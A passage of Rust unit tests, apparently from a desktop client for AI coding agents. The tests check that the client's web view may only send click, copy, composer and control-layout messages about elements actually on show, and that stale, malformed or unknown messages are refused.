            ask(&json!({"t": "dispatch", "key": "1", "id": id, "do": act}).to_string(), view, "1")
        };
        let fold =
            |view: &View, id: u64| ask(&json!({"t": "group", "key": "1", "id": id, "rev": 1}).to_string(), view, "1");
        let rects = |view: &View, id: &str| {
            let m = json!({"t": "controls", "key": "1", "rects": [[id, 0, 0, 10, 10]]});
            ask(&m.to_string(), view, "1").is_ok()
        };
        let view = View { rows: vec![block(50, None)], ..View::default() };
        assert_eq!(fold(&view, 50), Ok(Ask::Group(50)));
        for (id, act) in [(7, "send"), (7, "drop"), (7, "undo"), (7, "redo"), (7, "fold"), (7, "x")] {
            assert!(asked(&view, id, act).is_err(), "nothing held: {act}");
        }
        assert!(rects(&view, "chat-line:1:50:1") && !rects(&view, "chat-line:1:50:2"));
        assert!(!rects(&view, "chat-line:1:51:0") && !rects(&view, "chat-dispatch:1:send"));
        let view = View { rows: vec![block(50, None), block(60, Some(7))], ..View::default() };
        assert_eq!(asked(&view, 7, "send"), Ok(Ask::Dispatch { ask: 7, act: DispatchAct::Send }));
        assert_eq!(asked(&view, 7, "drop"), Ok(Ask::Dispatch { ask: 7, act: DispatchAct::Drop }));
        assert!(asked(&view, 8, "send").is_err(), "another ask's");
        assert!(fold(&view, 60).is_err(), "held words stay open");
        assert!(rects(&view, "chat-dispatch:1:send") && !rects(&view, "chat-group:1:60"));
    }

    #[test]
    fn the_slip_asks_only_what_it_shows() {
        let slip = |held: bool| AskSlip {
            id: 4,
            step: if held { "held" } else { "done" },
            status: String::new(),
            time: String::new(),
            heard: "hurry".into(),
            guess: String::new(),
            steps: Vec::new(),
            lines: vec![crate::board::Line::default()],
            held,
            line: None,
            life: None,
            replies: None,
            about: None,
            choices: vec![],
            offers: vec![],
            stay: "Start here",
            verb: "",
            cheer: None,
        };
        let asked = |view: &View, id: u64, act: &str| {
            ask(&json!({"t": "slip", "key": "ask", "id": id, "do": act}).to_string(), view, "ask")
        };
        let view = View { slip: Some(slip(true)), ..View::default() };
        assert_eq!(asked(&view, 4, "send"), Ok(Ask::Slip { ask: 4, act: SlipAct::Send }));
        assert_eq!(asked(&view, 4, "drop"), Ok(Ask::Slip { ask: 4, act: SlipAct::Drop }));
        assert_eq!(asked(&view, 4, "read"), Ok(Ask::Slip { ask: 4, act: SlipAct::Read }));
        assert_eq!(asked(&view, 4, "close"), Ok(Ask::Slip { ask: 4, act: SlipAct::Close }));
        assert!(asked(&view, 4, "esc").is_err(), "held, it is Drop");
        assert!(asked(&view, 4, "task").is_err() && asked(&view, 4, "reply").is_err(), "not offered");
        let waits = AskSlip { step: "asking", offers: vec!["reply", "task"], ..slip(false) };
        let waits = View { slip: Some(waits), ..View::default() };
        let task = SlipAct::Offer(crate::model::ask_bar::Offer::Task);
        assert_eq!(asked(&waits, 4, "task"), Ok(Ask::Slip { ask: 4, act: task }));
        assert_eq!(asked(&waits, 4, "reply"), Ok(Ask::Slip { ask: 4, act: SlipAct::Reply }));
        assert_eq!(asked(&waits, 4, "esc"), Ok(Ask::Slip { ask: 4, act: SlipAct::Esc }));
        // Another ask's, an unknown act, or Send with no words held: refused.
        assert!(asked(&view, 5, "send").is_err() && asked(&view, 4, "fold").is_err());
        let done = View { slip: Some(slip(false)), ..View::default() };
        assert!(asked(&done, 4, "send").is_err() && asked(&done, 4, "drop").is_err());
        assert!(asked(&View::default(), 4, "close").is_err(), "no slip, nothing to close");
        let rects = |view: &View, id: &str| {
            let m = json!({"t": "controls", "key": "ask", "rects": [[id, 0, 0, 10, 10]]});
            ask(&m.to_string(), view, "ask").is_ok()
        };
        for id in ["ask-slip", "ask-slip:send", "ask-slip:line:0", "ask-slip:line:1", "ask-slip:heard"] {
            assert_eq!(rects(&view, id), !id.ends_with("1") && !id.ends_with("heard"), "{id}");
        }
        assert!(!rects(&done, "ask-slip:send") && !rects(&View::default(), "ask-slip"));
        // A look-up told in plain words has its exact text too.
        let told = crate::board::Line { raw: Some("| a".into()), ..Default::default() };
        let looked = AskSlip { step: "asking", lines: vec![told, Default::default()], ..slip(false) };
        let looked = View { slip: Some(looked), ..View::default() };
        for (part, on) in [("0", true), ("1", true), ("2", false), ("0:raw", true), ("1:raw", false), ("raw", false)] {
            assert_eq!(rects(&looked, &format!("ask-slip:line:{part}")), on, "{part}");
        }
        // Listening before a word: its Heard line is drawn, empty.
        let quiet = AskSlip { step: "listening", heard: String::new(), lines: Vec::new(), ..slip(false) };
        let quiet = View { slip: Some(quiet), ..View::default() };
        assert!(rects(&quiet, "ask-slip:heard") && asked(&quiet, 4, "read").is_err());
    }

    #[test]
    fn the_page_asks_only_the_closed_set_about_rows_on_show() {
        let t = transcript();
        let view = view(&t, &look(&|_| false, &|_| false));
        let ids: Vec<u64> = t.items().map(|item| item.id).collect();
        let (say, group, lone) = (ids[0], ids[1], ids[4]);
        let asked = |mut m: Value| {
            m.as_object_mut().map(|m| m.extend([("key".into(), json!("1")), ("rev".into(), json!(view.revision))]));
            ask(&m.to_string(), &view, "1")
        };
        assert_eq!(asked(json!({"t": "ready"})), Ok(Ask::Ready));
        assert_eq!(asked(json!({"t": "moving", "on": true})), Ok(Ask::Moving(true)));
        assert_eq!(asked(json!({"t": "moving"})), Ok(Ask::Moving(false)));
        assert_eq!(asked(json!({"t": "frame"})), Ok(Ask::Frame));
        assert_eq!(asked(json!({"t": "group", "id": group})), Ok(Ask::Group(group)));
        assert_eq!(asked(json!({"t": "row", "id": lone})), Ok(Ask::Row(lone)));
        assert_eq!(
            asked(json!({"t": "link", "id": say, "n": 0, "cmd": true})),
            Ok(Ask::Link { id: say, n: 0, rev: view.revision, cmd: true, menu: false })
        );
        // A row inside a closed group is in the view, not on show; a group's id is not a row's; a
        // call has no links.
        assert!(asked(json!({"t": "row", "id": ids[2]})).is_err());
        assert!(asked(json!({"t": "diff_path", "id": ids[2], "file": 0})).is_err());
        assert!(asked(json!({"t": "group", "id": lone})).is_err());
        assert!(asked(json!({"t": "link", "id": lone, "n": 0})).is_err());
        // Another conversation's click, or one that names none, is not this one's.
        for stale in [json!({"t": "group", "id": group, "key": "2"}), json!({"t": "group", "id": group})] {
            assert!(ask(&stale.to_string(), &view, "1").is_err(), "{stale}");
        }
        // Nothing outside the set: no action by name, no URL, no key.
        for refused in [
            json!({"t": "action", "action": "Quit"}),
            json!({"t": "open", "url": "https://example.com"}),
            json!({"t": "group"}),
            json!({"id": group}),
            json!("ready"),
        ] {
            assert!(asked(refused.clone()).is_err(), "{refused}");
        }
        assert!(ask("{", &view, "1").is_err());
        assert!(ask(&" ".repeat(MAX_ASK + 1), &view, "1").is_err());
    }

    /// A Copy names a reply (plain, as written, a code block) or an open call's input or output on
    /// show: never a closed call's, a call's as a reply's, or a part it has not.
    #[test]
    fn a_copy_is_of_a_reply_or_an_open_calls_part_on_show() {
        let t = transcript();
        let ids: Vec<u64> = t.items().map(|item| item.id).collect();
        let (say, lone) = (ids[0], ids[4]);
        let asked = |view: &View, m: Value| {
            let mut m = m;
            m.as_object_mut().map(|m| m.extend([("key".into(), json!("1")), ("rev".into(), json!(view.revision))]));
            ask(&m.to_string(), view, "1")
        };
        let closed = view(&t, &look(&|_| false, &|_| false));
        let copy = |of: &str| json!({"t": "copy", "id": say, "of": of, "n": 0});
        assert_eq!(asked(&closed, copy("plain")), Ok(Ask::Copy { id: say, of: CopyOf::Plain, rev: closed.revision }));
        assert_eq!(asked(&closed, copy("md")), Ok(Ask::Copy { id: say, of: CopyOf::Markdown, rev: closed.revision }));
        assert_eq!(asked(&closed, copy("code")), Ok(Ask::Copy { id: say, of: CopyOf::Code(0), rev: closed.revision }));
        assert!(asked(&closed, json!({"t": "copy", "id": say, "of": "code"})).is_err(), "no block named");
        assert!(asked(&closed, json!({"t": "copy", "id": say, "of": "all"})).is_err());
        assert!(asked(&closed, json!({"t": "copy", "id": lone, "of": "md"})).is_err(), "a call is no reply");
        // A call's input, only while it is open; a running call printed nothing yet.
        let input = json!({"t": "copy", "id": lone, "of": "in"});
        assert!(asked(&closed, input.clone()).is_err(), "closed");
        let open = view(&t, &look(&|_| false, &|_| true));
        assert_eq!(asked(&open, input), Ok(Ask::Copy { id: lone, of: CopyOf::Input, rev: open.revision }));
        assert!(asked(&open, json!({"t": "copy", "id": lone, "of": "out"})).is_err(), "no output yet");
        // A command names no file to open.
        assert!(asked(&open, json!({"t": "call_file", "id": lone})).is_err());
        let menu = asked(&open, json!({"t": "link", "id": say, "n": 0, "menu": true}));
        assert_eq!(menu, Ok(Ask::Link { id: say, n: 0, rev: open.revision, cmd: false, menu: true }));
        assert_eq!(asked(&open, json!({"t": "pressed", "in": true})), Ok(Ask::Pressed(true)));
        // Each is a control the page may report, by the native ids.
        let rects = |view: &View, name: String| asked(view, json!({"t": "controls", "rects": [[name, 0, 0, 10, 10]]}));
        for name in [
            format!("chat-copy:1:{say}"),
            format!("chat-copy-md:1:{say}"),
            format!("chat-code-copy:1:{say}:0"),
            format!("chat-picture:1:{say}:0"),
        ] {
            assert!(matches!(rects(&closed, name.clone()), Ok(Ask::Controls(_))), "{name}");
        }
        assert!(matches!(rects(&open, format!("chat-io-copy:1:{lone}:in")), Ok(Ask::Controls(_))));
        // A call's part's only while drawn: open, and it has it.
        assert!(rects(&closed, format!("chat-io-copy:1:{lone}:in")).is_err());
        assert!(rects(&open, format!("chat-io-copy:1:{lone}:out")).is_err());
        for name in [
            format!("chat-copy:1:{lone}"),
            format!("chat-picture:1:{lone}:0"),
            format!("chat-picture:1:{say}:x"),
            format!("chat-io-copy:1:{say}:in"),
            format!("chat-io-copy:1:{lone}:x"),
        ] {
            assert!(rects(&open, name.clone()).is_err(), "{name}");
        }
    }

    fn with_foot(mut view: View) -> View {
        view.foot = Some(Foot {
            draft: Some(Draft { text: "héllo 👋".into(), ..Default::default() }),
            ghost: true,
            chips: vec![Chip { text: "Yes".into(), lit: true }],
            queue: Some(Queue {
                when: None,
                tip: None,
                now: Some("tip"),
                rows: vec![Queued { id: 7, text: "q".into(), edit: true }],
            }),
            brief: Some(Brief {
                state: BriefState::Ready,
                needs: false,
                status: "s".into(),
                next: "n".into(),
                needs_you: None,
                age: None,
                open: true,
                links: vec![
                    BriefLink { label: "#1".into(), kind: crate::summary::Kind::Pr, linked: true },
                    BriefLink { label: "doc".into(), kind: crate::summary::Kind::Url, linked: false },
                ],
                shelf: Some(BriefShelf {
                    task: 1,
                    tiles: vec![ProofTile {
                        n: 1,
                        before: None,
                        kind: crate::evidence::Kind::Screenshot,
                        label: "chart".into(),
                        verdict: None,
                        failing: false,
                        glyph: "▣".into(),
                        old: false,
                        gone: false,
                        said: None,
                    }],
                    snippet: None,
                    stale: vec![StaleProof { n: 3, glyph: "▣".into(), label: "old".into(), commit: None }],
                    stale_open: false,
                    glyphs: "▣ ◌1".into(),
                }),
            }),
            mic: Some(false),
            comment: true,
            ..Default::default()
        });
        view
    }

    /// The new-task box's asks: only a dropdown, tool or chip it drew; none in a conversation.
    #[test]
    fn the_new_task_boxs_asks_are_about_what_it_shows() {
        let pick = |mark| BoxPick { mark, label: "app".into(), set: false, colour: None, badge: None, branch: None };
        let task = TaskBox {
            native_height: Some(20),
            picks: vec![pick('>'), pick('@')],
            chips: vec![BoxChip { id: "compose-folder-clear".into(), text: "runs in ~/x".into(), crop: None }],
            caps: vec![("#", "project"), ("p1", "priority")],
            ..Default::default()
        };
        let mut view = View::default();
        let images = vec!["img-1".to_string()];
        view.foot = Some(Foot { start: Some("Start".into()), images, task: Some(task), ..Default::default() });
        let asked = |m: Value, view: &View| {
            let mut m = m;
            m.as_object_mut().map(|m| m.insert("key".into(), json!("box")));
            ask(&m.to_string(), view, "box")
        };
        let asked = |m: Value| asked(m, &view);
        assert_eq!(asked(json!({"t": "more", "mark": ">"})), Ok(Ask::More('>')));
        assert_eq!(asked(json!({"t": "more", "mark": "@"})), Ok(Ask::More('@')));
        assert!(asked(json!({"t": "more", "mark": "#"})).is_err(), "no project dropdown");
        assert!(asked(json!({"t": "pick", "mark": ">", "name": "app"})).is_err(), "no inline options");
        assert_eq!(asked(json!({"t": "more", "mark": "+"})), Ok(Ask::More('+')));
        assert!(asked(json!({"t": "more", "mark": "&"})).is_err(), "all it points at is in its row");
        assert_eq!(asked(json!({"t": "over", "marks": ["@"]})), Ok(Ask::Over(vec!['@'])));
        assert!(asked(json!({"t": "over", "marks": ["@", "#"]})).is_err(), "no project dropdown");
        assert!(asked(json!({"t": "over", "marks": []})).is_err());
        assert_eq!(asked(json!({"t": "sheet"})), Ok(Ask::Sheet));
        assert_eq!(asked(json!({"t": "tag", "mark": "#"})), Ok(Ask::Tag('#')));
        assert!(asked(json!({"t": "tag", "mark": "p1"})).is_err(), "typed, not a mark");
        assert!(asked(json!({"t": "switch"})).is_err(), "it goes to the workspace on show");
        assert!(asked(json!({"t": "there"})).is_err(), "there is room here");
        assert!(asked(json!({"t": "now"})).is_err(), "there is room here");
        for on in [None, Some("atlas".to_string())] {
            let mut view = view.clone();
            let offers = on.is_some();
            let waits = Some(crate::model::box_waits::Waits { line: "1 running here".into(), on });
            view.foot.as_mut().and_then(|foot| foot.task.as_mut()).unwrap().waits = waits;
            let there =
                |name: &str| ask(&json!({"t": "there", "on": name, "key": "box"}).to_string(), &view, "box").ok();
            assert_eq!((there("atlas"), there("birch")), (offers.then_some(Ask::There), None));
            assert_eq!(ask(&json!({"t": "now", "key": "box"}).to_string(), &view, "box"), Ok(Ask::Now));
        }
        let chip = asked(json!({"t": "chip", "id": "compose-folder-clear"}));
        assert_eq!(chip, Ok(Ask::Chip("compose-folder-clear".into())));
        assert!(asked(json!({"t": "open"})).is_err(), "open already");
        assert_eq!(asked(json!({"t": "start"})), Ok(Ask::Start));
        // Its controls by their native ids; another's refused.
        let rects = |name: &str| asked(json!({"t": "controls", "rects": [[name, 0, 0, 5, 5]]}));
        // A native field accepts layout from the page, never a second editor.
        assert!(rects("talk:field").is_ok());
        assert!(asked(json!({"t":"press","at":0})).is_err());
        assert!(asked(json!({"t":"drag","at":0})).is_err());
        assert!(asked(json!({"t":"caret","rect":[1,2,1,20]})).is_err());
        // A pasted image's × with them: one report, all known.
        let both =
            asked(json!({"t": "controls", "rects": [["talk-image:0", 0, 0, 5, 5], ["compose-start", 0, 9, 5, 5]]}));
        assert!(both.is_ok(), "{both:?}");
        assert!(rects("compose-call").is_err(), "no call");
        for name in ["picker:>", "picker:@", "picker:…", "compose-attach", "compose-start", "compose-folder-clear"] {
            assert!(rects(name).is_ok(), "{name}");
        }
        for name in [
            "read:>:0",
            "picker:#",
            "picker:&",
            "compose-pen",
            "compose-switch",
            "compose-there",
            "compose-now",
            "place-box",
            "talk-done",
            "talk-image:1",
        ] {
            assert!(rects(name).is_err(), "{name}");
        }
        // A conversation's composer has none of them.
        view.foot.as_mut().map(|foot| foot.task = None);
        let m = json!({"t": "more", "mark": ">", "key": "box"});
        assert!(ask(&m.to_string(), &view, "box").is_err());
    }

    /// The composer's asks: each about what it shows, the draft's places inside its text (UTF-16).
    #[test]
    fn the_composers_asks_are_about_what_it_shows() {
        use crate::summary::Act;
        let t = transcript();
        let bare = view(&t, &look(&|_| false, &|_| false));
        let view = with_foot(bare.clone());
        let asked = |m: Value| {
            let mut m = m;
            m.as_object_mut().map(|m| m.insert("key".into(), json!("1")));
            ask(&m.to_string(), &view, "1")
        };
        // "héllo 👋": 8 UTF-16 units.
        assert_eq!(asked(json!({"t": "press", "at": 8, "count": 2})), Ok(Ask::Press { at: 8, count: 2, shift: false }));
        assert!(asked(json!({"t": "press", "at": 9})).is_err());
        assert_eq!(asked(json!({"t": "drag", "at": 0})), Ok(Ask::Drag(0)));
        let caret = asked(json!({"t": "caret", "rect": [1, 2, 7, 16], "up": null, "down": 3}));
        assert_eq!(caret, Ok(Ask::Caret { rect: [1., 2., 7., 16.], up: None, down: Some(3) }));
        assert_eq!(asked(json!({"t": "queue", "id": 7, "edit": true})), Ok(Ask::Queue { id: 7, edit: true }));
        assert!(asked(json!({"t": "queue", "id": 8})).is_err());
        assert_eq!(asked(json!({"t": "queue_now"})), Ok(Ask::QueueNow));
        // A piece on the open shelf; a number past u32 is none, not wrapped to 1.
        assert_eq!(asked(json!({"t": "brief", "do": "proof", "n": 1})), Ok(Ask::Brief(Act::Proof(1))));
        assert!(asked(json!({"t": "brief", "do": "proof", "n": 4294967297_u64})).is_err());
        assert!(asked(json!({"t": "brief", "do": "proof", "n": 2})).is_err());
        // One of older code, folded: its line unfolds it, its chip is not drawn.
        assert!(asked(json!({"t": "brief", "do": "proof", "n": 3})).is_err());
        assert_eq!(asked(json!({"t": "brief", "do": "old-proof"})), Ok(Ask::Brief(Act::OldProof)));
        assert_eq!(
            asked(json!({"t": "brief", "do": "open", "n": 0})),
            Ok(Ask::Brief(Act::Open { n: 0, browser: false }))
        );
        assert!(asked(json!({"t": "brief", "do": "open", "n": 1})).is_err(), "an unchecked link opens nothing");
        assert_eq!(asked(json!({"t": "brief", "do": "take"})), Ok(Ask::Brief(Act::Take(None))));
        assert_eq!(asked(json!({"t": "brief", "do": "take", "n": 0})), Ok(Ask::Brief(Act::Take(Some(0)))));
        assert!(asked(json!({"t": "brief", "do": "take", "n": 1})).is_err());
        assert_eq!(asked(json!({"t": "mic"})), Ok(Ask::Mic));
        assert!(asked(json!({"t": "handoff"})).is_err(), "no handoff on show");
        assert!(asked(json!({"t": "handoff_continue"})).is_err(), "no handoff on show");
        assert_eq!(asked(json!({"t": "comment"})), Ok(Ask::Comment));
        assert!(asked(json!({"t": "offer", "do": "done"})).is_err(), "no offer on show");
        assert!(asked(json!({"t": "model"})).is_err(), "no picker: no model ask");
        assert!(asked(json!({"t": "start-agent"})).is_err(), "started: nothing to pick");
        let mut waits = view.clone();
        if let Some(foot) = &mut waits.foot {
            foot.picks = vec![StartChip { id: "start-agent", label: "claude".into(), title: "Agent", tip: "" }];
        }
        let picked = |t: &str| ask(&json!({"t": t, "key": "1"}).to_string(), &waits, "1");
        assert_eq!(picked("start-agent"), Ok(Ask::StartPick(StartPick::Agent)));
        assert!(picked("start-repo").is_err(), "not offered");
        // A copy in parts: each in range, at most `MAX_COPY_PARTS`; `of` 0 says too much.
        let copied =
            |part: u64, of: u64| asked(json!({"t": "copied", "serial": 3, "part": part, "of": of, "text": "b"}));
        assert_eq!(copied(1, 2), Ok(Ask::Copied { serial: 3, part: 1, of: 2, text: "b".into() }));
        assert!(copied(2, 2).is_err() && copied(0, MAX_COPY_PARTS as u64 + 1).is_err());
        assert!(asked(json!({"t": "copied", "serial": 3, "part": 0, "text": "b"})).is_err(), "no count");
        assert_eq!(copied(0, 0), Ok(Ask::Copied { serial: 3, part: 0, of: 0, text: "b".into() }));
        // Nothing of the composer while it is native.
        let native = |m: Value| ask(&m.to_string(), &bare, "1");
        for m in [
            json!({"t": "press", "at": 0, "key": "1"}),
            json!({"t": "queue_now", "key": "1"}),
            json!({"t": "mic", "key": "1"}),
        ] {
            assert!(native(m.clone()).is_err(), "{m}");
        }
        let rect = |name: &str| json!([name, 1.0, 2.0, 30.0, 4.0]);
        let controls = |names: &[&str]| json!({"t": "controls", "key": "1", "rects": names.iter().map(|n| rect(n)).collect::<Vec<_>>()});
        let ok = [
            "talk:field",
            "talk:chat-latest",
            "talk:queue-now",
            "talk:queue-edit:7",
            "talk:brief-link:0",
            "talk:suggest:0",
            "dictate-mic",
        ];
        assert!(matches!(ask(&controls(&ok).to_string(), &view, "1"), Ok(Ask::Controls(r)) if r.len() == ok.len()));
        for wrong in ["talk:queue-edit:8", "talk:brief-link:1", "talk:talk-model", "talk:anything"] {
            assert!(ask(&controls(&[wrong]).to_string(), &view, "1").is_err(), "{wrong}");
        }
        assert!(ask(&controls(&["talk:field"]).to_string(), &bare, "1").is_err());
        // The input method's composition, only while the draft has one.
        assert!(ask(&controls(&["talk:marked"]).to_string(), &view, "1").is_err(), "nothing marked");
        let mut marking = view.clone();
        if let Some(draft) = marking.foot.as_mut().and_then(|foot| foot.draft.as_mut()) {
            draft.marked = Some([0, 1]);
        }
        assert!(ask(&controls(&["talk:marked"]).to_string(), &marking, "1").is_ok());
    }

    #[test]
    fn an_opened_edit_carries_its_diff() {
        let t = transcript();
        let ids: Vec<u64> = t.items().map(|item| item.id).collect();
        let (first, edit) = (ids[1], ids[2]);
        let view = view(&t, &look(&|id| id == first, &|id| id == edit));
        let Row::Group { calls, .. } = &view.rows[1] else { panic!() };
        let diff = calls[1].diff.as_ref().expect("its diff");
        let file = &diff.files[0];
        assert_eq!((file.path.as_str(), file.added, file.removed), ("src/a.rs", 2, 1));
        assert!(file.lines.iter().any(|(sign, text)| *sign == '+' && text == "z"), "{:?}", file.lines);
        assert!(calls[0].diff.is_none(), "a command has none");
    }

    #[test]
    fn a_streaming_table_shows_whole_rows_only() {
        let mut t = Transcript::default();
        let said = |t: &Transcript| match &view(t, &look(&|_| false, &|_| false)).rows[..] {
            [Row::Say { text, .. }] => text.clone(),
            rows => panic!("{rows:?}"),
        };
        t.fold(Event::TextDelta { text: Text::new("Steps:\n| a | b |\n| `long_na") }, 1);
        assert_eq!(said(&t), "Steps:\n| a | b |\n", "the half-typed row waits");
        t.fold(Event::TextDelta { text: Text::new("me` | c |\n") }, 1);
        assert_eq!(said(&t), "Steps:\n| a | b |\n| `long_name` | c |\n");
        t.fold(Event::TextDelta { text: Text::new("Then pro") }, 1);
        assert!(said(&t).ends_with("Then pro"), "prose shows as it comes");
        t.fold(Event::TextDelta { text: Text::new("se.\n| x") }, 1);
        t.fold(Event::Text { text: Text::new("Steps:\n| a | b |\n| `long_name` | c |\nThen prose.\n| x") }, 1);
        assert!(said(&t).ends_with("| x"), "a finished reply shows whole");
        // A turn that fails mid-row: the reply is whole as it stands.
        let mut t = Transcript::default();
        t.fold(Event::TextDelta { text: Text::new("| a | b |\n| c") }, 1);
        t.fold(Event::Error { kind: "overloaded".into(), retrying: false }, 1);
        let shown = view(&t, &look(&|_| false, &|_| false));
        assert!(matches!(&shown.rows[0], Row::Say { text, streaming: false, .. } if text.ends_with("| c")));
        assert_eq!(settled("| a |\r| b", true), "| a |\r", "a bare CR ends a line too");
    }

    #[test]
    fn a_change_to_an_entry_bumps_its_revision_and_a_new_read_keeps_counting() {
        let mut t = Transcript::default();
        t.fold(Event::TextDelta { text: Text::new("Hel") }, 1);
        let rev = |t: &Transcript| t.items().last().map(|item| item.rev);
        let first = rev(&t);
        t.fold(Event::TextDelta { text: Text::new("lo") }, 1);
        assert!(rev(&t) > first, "a reply that grows is changed");
        // Full (`MAX_TEXT`): a delta keeps nothing and changes nothing.
        t.fold(Event::TextDelta { text: Text::new(&"x".repeat(transcript::MAX_TEXT)) }, 1);
        let full = (rev(&t), t.revision());
        t.fold(Event::TextDelta { text: Text::new("more") }, 1);
        assert_eq!((rev(&t), t.revision()), full);
        let (grown, total) = (rev(&t), t.revision());
        t.fold(start("a", "Bash", json!({"command": "ls"}), None), 1);
        assert_eq!(t.items().next().map(|item| item.rev), Some(grown.unwrap_or(0) + 1), "settled: changed");
        assert!(t.revision() > total);
        // A watched file read anew: its ids start again, its revisions do not.
        let before = t.revision();
        t.fold(Event::WatchFromStart, 1);
        t.fold(Event::Text { text: Text::new("other") }, 1);
        assert!(t.items().next().is_some_and(|item| item.id == 0 && item.rev > before));
    }

    #[test]
    fn a_click_on_an_entry_replaced_since_the_page_drew_it_is_refused() {
        let mut t = transcript();
        let drawn = view(&t, &look(&|_| false, &|_| false));
        let ids: Vec<u64> = t.items().map(|item| item.id).collect();
        let (say, group, lone) = (ids[0], ids[1], ids[4]);
        let click = |m: Value, at: u64, view: &View| {
            let mut m = m;
            m.as_object_mut().map(|m| m.extend([("key".into(), json!("1")), ("rev".into(), json!(at))]));
            ask(&m.to_string(), view, "1")
        };
        // The lone call ends after the page drew it: the same entry, its click still its own.
        t.fold(end("c", false), 2);
        let now = view(&t, &look(&|_| false, &|_| false));
        assert_eq!(click(json!({"t": "row", "id": lone}), drawn.revision, &now), Ok(Ask::Row(lone)));
        assert_eq!(click(json!({"t": "group", "id": group}), drawn.revision, &now), Ok(Ask::Group(group)));
        // No revision: none.
        assert!(ask(&json!({"t": "group", "id": group, "key": "1"}).to_string(), &now, "1").is_err());
        // A watched file read anew: its ids start again, each another entry than the one drawn.
        t.fold(Event::WatchFromStart, 3);
        t.fold(Event::Text { text: Text::new("Looking.") }, 3);
        t.fold(start("a", "Bash", json!({"command": "ls"}), None), 3);
        t.fold(start("b", "Bash", json!({"command": "pwd"}), None), 3);
        let replaced = view(&t, &look(&|_| false, &|_| false));
        assert!(click(json!({"t": "link", "id": say, "n": 0}), drawn.revision, &replaced).is_err());
        assert!(click(json!({"t": "group", "id": group}), drawn.revision, &replaced).is_err());
        let link = click(json!({"t": "link", "id": say, "n": 0}), replaced.revision, &replaced);
        assert_eq!(link, Ok(Ask::Link { id: say, n: 0, rev: replaced.revision, cmd: false, menu: false }));
    }

    #[test]
    fn the_pages_controls_are_the_native_ids_of_rows_on_show() {
        let t = transcript();
        let mut view = view(&t, &look(&|_| false, &|_| false));
        let ids: Vec<u64> = t.items().map(|item| item.id).collect();
        let rect = |name: String| json!([name, 1.0, 2.0, 30.0, 4.0]);
        let m = json!({"t": "controls", "key": "1", "rects": [rect(format!("chat-group:1:{}", ids[1])), rect(format!("chat-row:1:{}", ids[4]))]});
        let Ok(Ask::Controls(rects)) = ask(&m.to_string(), &view, "1") else { panic!() };
        assert_eq!(rects[0], (format!("chat-group:1:{}", ids[1]), [1., 2., 30., 4.]));
        // A call drawn as its proof has the proof's; another call has none.
        let proof = format!("chat-proof:1:{}", ids[4]);
        let m = json!({"t": "controls", "key": "1", "rects": [rect(proof.clone())]});
        assert!(ask(&m.to_string(), &view, "1").is_err());
        let call = view.rows.iter_mut().find_map(|row| match row {
            Row::Call(call) if call.id == ids[4] => Some(call),
            _ => None,
        });
        call.unwrap().proof = Some(ProofRow {
            task: 1,
            n: 1,
            kind: crate::evidence::Kind::Snippet,
            label: "made-up words".into(),
            role: None,
            verdict: None,
            failing: false,
            snippet: None,
            commit: None,
            dirty: false,
            place: None,
            lead: String::new(),
            said: String::new(),
        });
        // One not on show is left out; the others stay.
        for unknown in ["talk:talk-start".into(), format!("chat-group:2:{}", ids[1]), format!("chat-row:1:{}", ids[2])]
        {
            let m = json!({"t": "controls", "key": "1", "rects": [rect(unknown.clone()), rect(proof.clone())]});
            assert_eq!(
                ask(&m.to_string(), &view, "1"),
                Ok(Ask::Controls(vec![(proof.clone(), [1., 2., 30., 4.])])),
                "{unknown}"
            );
        }
        for wrong in [
            json!({"t": "controls", "key": "1", "rects": [[format!("chat-row:1:{}", ids[4]), 0, 0, -1, 1]]}),
            json!({"t": "controls", "key": "1", "rects": [[format!("chat-row:1:{}", ids[4]), 0, 0]]}),
        ] {
            assert!(ask(&wrong.to_string(), &view, "1").is_err(), "{wrong}");
        }
        let many =
            json!({"t": "controls", "key": "1", "rects": vec![rect(format!("chat-row:1:{}", ids[4])); MAX_RECTS + 1]});
        assert!(ask(&many.to_string(), &view, "1").is_err());
        // An agent's message's own control, for its own row alone.
        let mut view = view;
        let (who, colour, text) = ("From task 1".to_string(), Default::default(), "x".to_string());
        view.rows.push(Row::Message(MessageRow {
            id: 900,
            born: 0,
            goes: true,
            who,
            colour,
            reply: None,
            text,
            status: None,
        }));
        let of = |id: u64| {
            ask(
                &json!({"t": "controls", "key": "1", "rects": [rect(format!("chat-message:1:{id}"))]}).to_string(),
                &view,
                "1",
            )
        };
        assert!(of(900).is_ok() && of(ids[1]).is_err());
        // Its heading's click, while it leads somewhere.
        let click = json!({"t": "row", "id": 900, "key": "1", "rev": 1}).to_string();
        assert_eq!(ask(&click, &view, "1"), Ok(Ask::Row(900)));
        if let Some(Row::Message(message)) = view.rows.last_mut() {
            message.goes = false;
        }
        assert!(ask(&click, &view, "1").is_err());
    }

    /// The page's press on a waiting row: only a button it draws, by kind and number; one that
    /// cannot go now, never. A draft's number and a revision never stand for each other.
    #[test]
    fn a_waiting_rows_buttons_are_those_the_view_draws() {
        let row = |of, id, act, ready, refuse| FootRow {
            who: "To task 2".into(),
            colour: Default::default(),
            reply: None,
            text: "x".into(),
            status: "Waiting",
            asks: RowAsks { of, id, why: String::new(), advice: String::new(), act, ready, refuse },
        };
        let asks = vec![
            row("draft", 3, RowAct::Send, false, RowAct::Decline),
            row("setting", 7, RowAct::Set, true, RowAct::Keep),
        ];
        let view = View { asks, ..View::default() };
        let press = |of: &str, id: u64, act: &str| {
            ask(&json!({"t": "row-ask", "key": "1", "of": of, "id": id, "do": act}).to_string(), &view, "1").ok()
        };
        assert_eq!(press("setting", 7, "set"), Some(Ask::RowAsk { id: 7, act: RowAct::Set }));
        assert_eq!(press("draft", 3, "decline"), Some(Ask::RowAsk { id: 3, act: RowAct::Decline }));
        for (of, id, act) in [("draft", 3, "send"), ("draft", 7, "set"), ("setting", 7, "send"), ("setting", 8, "set")]
        {
            assert_eq!(press(of, id, act), None, "{of} {id} {act}");
        }
        let sent = serde_json::to_value(&view.asks[1].asks).unwrap();
        assert_eq!(sent["act"], json!({"name": "set", "label": "Set it"}));
        for act in [
            RowAct::Send,
            RowAct::Copy,
            RowAct::Decline,
            RowAct::Set,
            RowAct::Keep,
            RowAct::Move,
            RowAct::Stay,
            RowAct::Add,
            RowAct::Skip,
            RowAct::Leave,
            RowAct::Drop,
        ] {
            assert_eq!(RowAct::named(act.name()), Some(act));
        }
    }

    fn call_at(t: &mut Transcript, id: &str, tool: &str, station: crate::activity::Station, label: &str, at: u64) {
        let event = Event::ToolStart {
            id: id.into(),
            parent: None,
            tool: tool.into(),
            station,
            label: label.into(),
            detail: Text::new("{}"),
            diff: None,
            gist: None,
        };
        t.fold(event, at);
